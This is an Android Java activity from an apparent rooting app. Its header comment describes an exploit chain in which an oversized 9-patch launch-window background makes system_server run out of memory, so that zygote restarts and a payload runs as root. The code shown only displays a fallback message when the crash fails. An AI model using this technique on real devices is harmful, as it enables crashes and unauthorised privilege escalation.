package com.puraroot;

import android.app.Activity;
import android.os.Bundle;
import android.widget.TextView;

/**
 * Launching this activity (CrashTheme: windowBackground = splash_huge,
 * a 7293x7293 9-patch) makes system_server decode a ~210MB bitmap for
 * the starting window -> OOM -> zygote restart -> payload runs uid 0.
 * Ported from SystemCrasher (github.com/leon1006965/SystemCrasher).
 */
public class CrashActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        TextView t = new TextView(this);
        t.setText("system_server survived.\n\nIf you can read this, "
                + "the oversized launch window did not take down the "
                + "system. Tap back and try again.");
        t.setTextColor(0xFFFFFFFF);
        t.setTextSize(16);
        t.setGravity(0x11);
        t.setBackgroundColor(0xFF0B1020);
        int p = (int) (32 * getResources().getDisplayMetrics().density);
        t.setPadding(p, p, p, p);
        setContentView(t);
    }
}
